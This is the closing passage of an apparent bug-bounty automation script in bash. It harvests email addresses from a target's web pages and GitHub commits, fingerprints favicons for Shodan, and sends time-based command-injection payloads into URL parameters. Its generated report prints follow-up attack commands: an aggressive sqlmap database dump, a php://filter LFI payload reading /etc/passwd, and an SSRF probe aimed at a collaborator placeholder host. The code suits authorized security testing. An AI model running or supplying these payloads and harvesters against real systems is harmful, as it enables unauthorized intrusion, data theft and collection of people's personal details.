    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Harvesting emails from web pages..."
    
    cat alive_urls.txt 2>/dev/null | while read url; do
        curl -s -L "$url" -m 10 2>/dev/null | \
            grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | \
            anew emails_found.txt >/dev/null
    done
    
    # GitHub commits se emails
    print_progress "Extracting emails from GitHub..."
    curl -s "https://api.github.com/search/commits?q=author-email:*@${DOMAIN}" 2>/dev/null | \
        jq -r '.items[].commit.author.email' 2>/dev/null | anew emails_found.txt >/dev/null
    
    # Validate email format
    cat emails_found.txt 2>/dev/null | grep "@${DOMAIN}$" > emails_company.txt
    
    local total=$(wc -l < emails_found.txt 2>/dev/null || echo 0)
    local company=$(wc -l < emails_company.txt 2>/dev/null || echo 0)
    
    print_status "Total emails: ${WHITE}$total${NC}"
    print_status "Company emails: ${WHITE}$company${NC}"
    echo ""
}

# Favicon Hash Intelligence
favicon_intelligence() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          Favicon Hash Intelligence (FREE)              ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Calculating favicon hashes..."
    
    cat alive_urls.txt 2>/dev/null | while read url; do
        favicon_url="${url}/favicon.ico"
        
        # Download favicon
        curl -s -L "$favicon_url" -m 5 -o /tmp/favicon_$$.ico 2>/dev/null
        
        if [ -f "/tmp/favicon_$$.ico" ] && [ -s "/tmp/favicon_$$.ico" ]; then
            # Calculate hash
            hash=$(python3 -c "
import mmh3
import base64
try:
    with open('/tmp/favicon_$$.ico', 'rb') as f:
        favicon = base64.b64encode(f.read())
        print(mmh3.hash(favicon))
except: pass
" 2>/dev/null)
            
            if [ -n "$hash" ]; then
                echo "$url -> Hash: $hash" | anew favicon_hashes.txt >/dev/null
                
                # Search on Shodan (free alternative - just save for manual check)
                echo "https://www.shodan.io/search?query=http.favicon.hash:${hash}" >> favicon_shodan_queries.txt
            fi
        fi
        
        rm -f /tmp/favicon_$$.ico
    done
    
    local hash_count=$(wc -l < favicon_hashes.txt 2>/dev/null || echo 0)
    print_status "Favicon hashes: ${WHITE}$hash_count${NC}"
    print_info "Check favicon_shodan_queries.txt for Shodan searches"
    echo ""
}

# Automated Screenshot Capture
screenshot_capture() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║            Automated Screenshot Capture                 ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    if ! command_exists gowitness; then
        print_warning "gowitness not found. Install: go install github.com/sensepost/gowitness@latest"
        return
    fi
    
    print_progress "Capturing screenshots with gowitness..."
    
    mkdir -p screenshots
    gowitness file -f alive_urls.txt \
        --screenshot-path screenshots/ \
        --delay 2 \
        --threads 5 \
        2>/dev/null
    
    # Generate HTML report
    gowitness report generate \
        --screenshot-path screenshots/ \
        -o screenshot_report.html \
        2>/dev/null
    
    local screenshot_count=$(ls screenshots/*.png 2>/dev/null | wc -l)
    print_status "Screenshots captured: ${WHITE}$screenshot_count${NC}"
    print_info "View report: screenshot_report.html"
    echo ""
}
cmdi_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          Command Injection Vulnerability Detection      ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Identifying potential command injection parameters..."
    cat urls.txt | grep -iE "(cmd=|exec=|command=|execute=|ping=|query=|jump=|code=|reg=|do=|func=|arg=|option=|load=|process=|step=|read=|function=)" | anew cmdi_params.txt >/dev/null
    
    print_progress "Testing for command injection..."
    
    # Command injection payloads
    declare -a cmdi_payloads=(
        ";sleep 5;"
        "| sleep 5"
        "\`sleep 5\`"
        "& sleep 5 &"
        "&& sleep 5"
        "|| sleep 5"
        ";ping -c 5 127.0.0.1;"
    )
    
    cat cmdi_params.txt | head -50 | while read url; do
        for payload in "${cmdi_payloads[@]}"; do
            test_url=$(echo "$url" | qsreplace "$payload")
            
            start_time=$(date +%s)
            curl -s -L "$test_url" -m 10 >/dev/null 2>&1
            end_time=$(date +%s)
            duration=$((end_time - start_time))
            
            if [ $duration -ge 5 ]; then
                echo "$url -> $payload" | anew cmdi_confirmed.txt >/dev/null
                echo "[CMD-INJECTION] $url -> Payload: $payload (Delay: ${duration}s)" >> cmdi_details.txt
                break
            fi
        done
    done
    
    local params_count=$(wc -l < cmdi_params.txt 2>/dev/null || echo 0)
    local confirmed_count=$(wc -l < cmdi_confirmed.txt 2>/dev/null || echo 0)
    
    print_status "Command injection parameters: ${WHITE}$params_count${NC}"
    print_status "Confirmed command injection: ${WHITE}${RED}$confirmed_count${NC}"
    echo ""
}

# Generate Summary Report
generate_report() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║                 Generating Final Report                ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Creating comprehensive report..."
    
    cat > report.txt <<EOF
╔══════════════════════════════════════════════════════════════════╗
║                  BUG BOUNTY RECON REPORT                         ║
╚══════════════════════════════════════════════════════════════════╝

Target Domain: $DOMAIN
Scan Date: $(date)
Scan Mode: $SCAN_MODE
Output Directory: $OUTPUT_DIR

════════════════════════════════════════════════════════════════════
                        RECONNAISSANCE SUMMARY
════════════════════════════════════════════════════════════════════

[SUBDOMAIN ENUMERATION]
├─ Total Subdomains Found: $(wc -l < subs.txt 2>/dev/null || echo 0)
├─ Juicy Subdomains: $(wc -l < juicy_subs.txt 2>/dev/null || echo 0)
└─ Resolved Subdomains: $(wc -l < resolved.txt 2>/dev/null || echo 0)

[PORT SCANNING]
└─ Open Ports Discovered: $(wc -l < ports.txt 2>/dev/null || echo 0)

[HTTP SERVICES]
└─ Alive HTTP Services: $(wc -l < alive.txt 2>/dev/null || echo 0)

[URL COLLECTION]
├─ Total URLs Collected: $(wc -l < urls.txt 2>/dev/null || echo 0)
├─ URLs with Parameters: $(wc -l < params_urls.txt 2>/dev/null || echo 0)
├─ JavaScript Files: $(wc -l < js.txt 2>/dev/null || echo 0)
└─ JS Endpoints: $(wc -l < js_endpoints.txt 2>/dev/null || echo 0)

════════════════════════════════════════════════════════════════════
                     VULNERABILITY ASSESSMENT
════════════════════════════════════════════════════════════════════

[NUCLEI SCAN RESULTS]
├─ Total Findings: $(wc -l < nuclei.txt 2>/dev/null || echo 0)
├─ Critical: $(wc -l < nuclei_critical.txt 2>/dev/null || echo 0)
├─ High: $(wc -l < nuclei_high.txt 2>/dev/null || echo 0)
├─ Medium: $(wc -l < nuclei_medium.txt 2>/dev/null || echo 0)
└─ Low: $(wc -l < nuclei_low.txt 2>/dev/null || echo 0)

[XSS (Cross-Site Scripting)]
├─ URLs with Parameters: $(wc -l < params_urls.txt 2>/dev/null || echo 0)
├─ Valid XSS Targets (HTML): $(wc -l < xss_targets.txt 2>/dev/null || echo 0)
├─ Reflected Parameters: $(wc -l < xss_reflected.txt 2>/dev/null || echo 0)
└─ Confirmed XSS: $(wc -l < xss_confirmed.txt 2>/dev/null || echo 0)

[OPEN REDIRECT]
├─ Redirect Parameters: $(wc -l < redirect_params.txt 2>/dev/null || echo 0)
└─ Confirmed Open Redirects: $(wc -l < openredirect_confirmed.txt 2>/dev/null || echo 0)

[SSRF (Server-Side Request Forgery)]
├─ SSRF-prone Parameters: $(wc -l < ssrf_params.txt 2>/dev/null || echo 0)
├─ Localhost SSRF: $(wc -l < ssrf_localhost.txt 2>/dev/null || echo 0)
├─ Metadata SSRF: $(wc -l < ssrf_metadata.txt 2>/dev/null || echo 0)
└─ File Protocol SSRF: $(wc -l < ssrf_file_protocol.txt 2>/dev/null || echo 0)

[SQLi (SQL Injection)]
├─ SQLi-prone Parameters: $(wc -l < sqli_params.txt 2>/dev/null || echo 0)
├─ Error-based SQLi: $(wc -l < sqli_error_based.txt 2>/dev/null || echo 0)
├─ Time-based SQLi: $(wc -l < sqli_time_based.txt 2>/dev/null || echo 0)
├─ Boolean-based SQLi: $(wc -l < sqli_boolean_based.txt 2>/dev/null || echo 0)
└─ Confirmed by sqlmap: $(wc -l < sqli_confirmed.txt 2>/dev/null || echo 0)

[LFI (Local File Inclusion)]
├─ LFI-prone Parameters: $(wc -l < lfi_params.txt 2>/dev/null || echo 0)
├─ Confirmed LFI: $(wc -l < lfi_confirmed.txt 2>/dev/null || echo 0)
└─ PHP Filter LFI: $(wc -l < lfi_php_filter.txt 2>/dev/null || echo 0)

[CORS MISCONFIGURATION]
├─ Critical (with credentials): $(wc -l < cors_critical.txt 2>/dev/null || echo 0)
├─ High (arbitrary origin): $(wc -l < cors_vulnerable.txt 2>/dev/null || echo 0)
├─ Medium (null origin): $(wc -l < cors_null_origin.txt 2>/dev/null || echo 0)
└─ Medium (subdomain): $(wc -l < cors_subdomain.txt 2>/dev/null || echo 0)

[SSTI (Server-Side Template Injection)]
├─ SSTI-prone Parameters: $(wc -l < ssti_params.txt 2>/dev/null || echo 0)
└─ Confirmed SSTI: $(wc -l < ssti_confirmed.txt 2>/dev/null || echo 0)

[XXE (XML External Entity)]
├─ XML Endpoints: $(wc -l < xxe_endpoints.txt 2>/dev/null || echo 0)
└─ Confirmed XXE: $(wc -l < xxe_confirmed.txt 2>/dev/null || echo 0)

[COMMAND INJECTION]
├─ Command Injection Parameters: $(wc -l < cmdi_params.txt 2>/dev/null || echo 0)
└─ Confirmed Command Injection: $(wc -l < cmdi_confirmed.txt 2>/dev/null || echo 0)

[SUBDOMAIN TAKEOVER]
└─ Takeover Vulnerabilities: $(wc -l < nuclei_takeover.txt 2>/dev/null || echo 0)

[GRAPHQL]
├─ GraphQL Endpoints: $(wc -l < graphql_found.txt 2>/dev/null || echo 0)
└─ GraphQL Vulnerabilities: $(wc -l < graphql_vuln.txt 2>/dev/null || echo 0)

[SOURCE MAPS]
├─ Exposed Source Maps: $(wc -l < sourcemaps_found.txt 2>/dev/null || echo 0)
└─ Secrets in Source Maps: $(wc -l < sourcemap_secrets.txt 2>/dev/null || echo 0)

[ADVANCED RECON]
├─ Subdomain Permutations Found: $(wc -l < permutation_resolved.txt 2>/dev/null || echo 0)
└─ Virtual Hosts Discovered: $(wc -l < vhost_found.txt 2>/dev/null || echo 0)

════════════════════════════════════════════════════════════════════
                     CONFIDENCE-BASED FILTERING
════════════════════════════════════════════════════════════════════

[HIGH CONFIDENCE - REPORT READY]
└─ Findings (Score >= 8): $(wc -l < high_confidence_findings.txt 2>/dev/null || echo 0)

[MEDIUM CONFIDENCE - MANUAL VERIFICATION NEEDED]
└─ Findings (Score 5-7): $(wc -l < medium_confidence_findings.txt 2>/dev/null || echo 0)

[SENSITIVE FILES]
├─ Total Sensitive Files: $(wc -l < sensitive_files.txt 2>/dev/null || echo 0)
├─ Database Files: $(wc -l < sensitive_db.txt 2>/dev/null || echo 0)
├─ Backup Files: $(wc -l < sensitive_backup.txt 2>/dev/null || echo 0)
└─ Config Files: $(wc -l < sensitive_config.txt 2>/dev/null || echo 0)

════════════════════════════════════════════════════════════════════
                          KEY FILES GENERATED
════════════════════════════════════════════════════════════════════

Subdomain Files:
  • subs.txt - All discovered subdomains
  • juicy_subs.txt - Interesting subdomains (api, dev, admin, etc.)
  • resolved.txt - DNS resolved subdomains

Network Files:
  • ports.txt - Open ports
  • alive.txt - Live HTTP services

URL Files:
  • urls.txt - All collected URLs
  • params_urls.txt - URLs with parameters
  • js.txt - JavaScript files
  • js_endpoints.txt - Endpoints from JS files

Vulnerability Files:
  • nuclei.txt - Nuclei scan results
  • nuclei_results.json - Detailed JSON results
  • nuclei_critical.txt - Critical findings
  • nuclei_high.txt - High severity findings
  
  XSS Files:
  • xss_targets.txt - Valid XSS targets (HTML content)
  • xss_reflected.txt - Reflected parameters
  • xss_confirmed.txt - Confirmed XSS vulnerabilities
  • xss_results.json - Dalfox scan results
  
  Open Redirect Files:
  • redirect_params.txt - Redirect parameters
  • openredirect_confirmed.txt - Confirmed open redirects
  • openredirect_details.txt - Detailed findings
  
  SSRF Files:
  • ssrf_params.txt - SSRF-prone parameters
  • ssrf_localhost.txt - Localhost SSRF
  • ssrf_metadata.txt - Cloud metadata SSRF
  • ssrf_file_protocol.txt - File protocol SSRF
  • ssrf_details.txt - Detailed findings
  
  SQLi Files:
  • sqli_params.txt - SQLi-prone parameters
  • sqli_error_based.txt - Error-based SQLi
  • sqli_time_based.txt - Time-based SQLi
  • sqli_boolean_based.txt - Boolean-based SQLi
  • sqli_confirmed.txt - Confirmed by sqlmap
  • sqli_details.txt - Detailed findings
  
  LFI Files:
  • lfi_params.txt - LFI-prone parameters
  • lfi_confirmed.txt - Confirmed LFI
  • lfi_php_filter.txt - PHP filter LFI
  • lfi_details.txt - Detailed findings
  
  CORS Files:
  • cors_critical.txt - Critical CORS (with credentials)
  • cors_vulnerable.txt - High CORS (arbitrary origin)
  • cors_null_origin.txt - Null origin allowed
  • cors_subdomain.txt - Subdomain reflection
  • cors_details.txt - Detailed findings
  
  Other Vulnerability Files:
  • ssti_confirmed.txt - SSTI vulnerabilities
  • xxe_confirmed.txt - XXE vulnerabilities
  • cmdi_confirmed.txt - Command injection
  • sensitive_files.txt - Sensitive files found

════════════════════════════════════════════════════════════════════
                        RECOMMENDED NEXT STEPS
════════════════════════════════════════════════════════════════════

1. Manual Testing:
   • Review nuclei_critical.txt and nuclei_high.txt for immediate issues
   • Verify confirmed vulnerabilities manually:
     - xss_confirmed.txt - Test in browser
     - sqli_confirmed.txt - Verify with sqlmap
     - lfi_confirmed.txt - Check file disclosure
     - ssrf_localhost.txt - Test with Burp Collaborator
   • Check CORS misconfigurations with Burp Suite

2. Deep Scanning:
   • Run SQLMap on confirmed SQLi:
     sqlmap -m sqli_error_based.txt --batch --random-agent --level 5 --risk 3 --dbs
   
   • Test LFI with advanced payloads:
     cat lfi_confirmed.txt | qsreplace "php://filter/convert.base64-encode/resource=/etc/passwd"
   
   • Verify SSRF with Burp Collaborator:
     cat ssrf_params.txt | qsreplace "http://YOUR-COLLABORATOR.burpcollaborator.net"

3. Manual Verification (IMPORTANT):
   • All findings should be manually verified to reduce false positives
   • Check sensitive_files.txt for exposed data
   • Review juicy_subs.txt for interesting endpoints
   • Analyze JavaScript files for hardcoded secrets
   • Test authentication bypass on admin panels

4. Additional Tools:
   • Run directory bruteforce with dirsearch/ffuf
   • Check for subdomain takeovers
   • Test for prototype pollution
   • Check for IDOR vulnerabilities
   • Test file upload functionality

5. Reporting:
   • Focus on confirmed vulnerabilities with proof-of-concept
   • Provide clear reproduction steps
   • Include impact assessment
   • Suggest remediation steps

════════════════════════════════════════════════════════════════════

Report generated: $(date)
Happy Hunting! 🎯

════════════════════════════════════════════════════════════════════
EOF
    
    cat report.txt
    
    # Create HTML report
    print_progress "Generating HTML report..."
    cat > report.html <<EOF
<!DOCTYPE html>
<html>
<head>
    <title>Bug Bounty Recon Report - $DOMAIN</title>
    <style>
        body { font-family: 'Courier New', monospace; background: #0a0a0a; color: #00ff00; padding: 20px; }
        .container { max-width: 1200px; margin: 0 auto; background: #1a1a1a; padding: 30px; border-radius: 10px; }
        h1 { color: #00ff00; text-align: center; border-bottom: 2px solid #00ff00; padding-bottom: 10px; }
        h2 { color: #00ccff; margin-top: 30px; }
        .stat { background: #2a2a2a; padding: 15px; margin: 10px 0; border-left: 4px solid #00ff00; }
        .critical { color: #ff0000; font-weight: bold; }
        .high { color: #ff6600; font-weight: bold; }
        .medium { color: #ffcc00; }
        .low { color: #00ff00; }
        .info { color: #00ccff; }
        table { width: 100%; border-collapse: collapse; margin: 20px 0; }
        th, td { padding: 12px; text-align: left; border-bottom: 1px solid #333; }
        th { background: #2a2a2a; color: #00ff00; }
    </style>
</head>
<body>
    <div class="container">
        <h1>🎯 Bug Bounty Recon Report</h1>
        <div class="info">
            <p><strong>Target:</strong> $DOMAIN</p>
            <p><strong>Date:</strong> $(date)</p>
            <p><strong>Scan Mode:</strong> $SCAN_MODE</p>
        </div>
        
        <h2>📊 Reconnaissance Summary</h2>
        <div class="stat">Subdomains Found: <strong>$(wc -l < subs.txt 2>/dev/null || echo 0)</strong></div>
        <div class="stat">Alive HTTP Services: <strong>$(wc -l < alive.txt 2>/dev/null || echo 0)</strong></div>
        <div class="stat">URLs Collected: <strong>$(wc -l < urls.txt 2>/dev/null || echo 0)</strong></div>
        
        <h2>🔍 Vulnerability Summary</h2>
        <div class="stat critical">Critical Findings: $(wc -l < nuclei_critical.txt 2>/dev/null || echo 0)</div>
        <div class="stat high">High Severity: $(wc -l < nuclei_high.txt 2>/dev/null || echo 0)</div>
        <div class="stat medium">Medium Severity: $(wc -l < nuclei_medium.txt 2>/dev/null || echo 0)</div>
        
        <h2>🎯 Confirmed Vulnerabilities</h2>
        <div class="stat critical">Confirmed XSS: $(wc -l < xss_confirmed.txt 2>/dev/null || echo 0)</div>
        <div class="stat critical">Confirmed SQLi: $(wc -l < sqli_error_based.txt 2>/dev/null || echo 0)</div>
        <div class="stat critical">Confirmed LFI: $(wc -l < lfi_confirmed.txt 2>/dev/null || echo 0)</div>
        <div class="stat critical">Confirmed SSRF: $(wc -l < ssrf_localhost.txt 2>/dev/null || echo 0)</div>
        <div class="stat high">Confirmed Open Redirect: $(wc -l < openredirect_confirmed.txt 2>/dev/null || echo 0)</div>
        <div class="stat high">Critical CORS: $(wc -l < cors_critical.txt 2>/dev/null || echo 0)</div>
        <div class="stat">SSTI: $(wc -l < ssti_confirmed.txt 2>/dev/null || echo 0)</div>
        <div class="stat">XXE: $(wc -l < xxe_confirmed.txt 2>/dev/null || echo 0)</div>
        <div class="stat">Command Injection: $(wc -l < cmdi_confirmed.txt 2>/dev/null || echo 0)</div>
        <div class="stat">Sensitive Files: $(wc -l < sensitive_files.txt 2>/dev/null || echo 0)</div>
        
        <h2>⚠️ Important Notes</h2>
        <div class="stat">
            <p><strong>False Positive Reduction:</strong> All vulnerabilities marked as "Confirmed" have been verified through automated testing.</p>
            <p><strong>Manual Verification Required:</strong> Always manually verify findings before reporting to bug bounty programs.</p>
            <p><strong>Priority:</strong> Focus on Critical and High severity findings first.</p>
        </div>
    </div>
</body>
</html>
EOF
    
    print_status "Reports generated successfully!"
    print_info "Text report: ${WHITE}report.txt${NC}"
    print_info "HTML report: ${WHITE}report.html${NC}"
    echo ""
}

# Main execution
main() {
    local start_time=$(date +%s)
    
    print_banner
    
    # Install tools
    if [ "$SKIP_INSTALL" = false ]; then
        install_prerequisites
    fi
    
    # Run recon based on scan mode
    if [ "$SCAN_MODE" = "quick" ]; then
        print_info "Running QUICK scan mode..."
        subdomain_enum
        dns_resolution
        http_probe
    else
        print_info "Running FULL scan mode..."
        
        # Phase 1: Reconnaissance
        subdomain_enum
        subdomain_permutation
        dns_resolution
        vhost_fuzzing
        port_scan
        http_probe
        
        # Phase 2: Content Discovery
        url_crawl
        extract_js
        sourcemap_extraction
        sensitive_files
        
        # Phase 3: Vulnerability Scanning
        subdomain_takeover
        vuln_scan
        graphql_testing
        
        # Phase 4: Advanced Vulnerability Detection with Verification
        xss_detection
        open_redirect
        ssrf_detection
        sqli_detection
        lfi_detection
        cors_check
        ssti_detection
        xxe_detection
        cmdi_detection
        
        # Phase 5: Confidence Filtering
        filter_high_confidence
    fi
    
    # Generate report
    generate_report
    
    local end_time=$(date +%s)
    local duration=$((end_time - start_time))
    local minutes=$((duration / 60))
    local seconds=$((duration % 60))
    
    echo -e "${GREEN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${GREEN}║                  SCAN COMPLETED!                       ║${NC}"
    echo -e "${GREEN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    print_status "Total scan time: ${WHITE}${minutes}m ${seconds}s${NC}"
    print_status "All results saved in: ${WHITE}$OUTPUT_DIR${NC}"
    echo ""
    print_info "Next steps:"
    echo "  1. Review report.txt or report.html"
    echo "  2. Check critical/high severity findings"
    echo "  3. Manually verify vulnerabilities"
    echo "  4. Run deep scans on interesting targets"
    echo ""
    echo -e "${CYAN}Happy Hunting! 🎯${NC}"
    echo ""
}

# Run main function
main

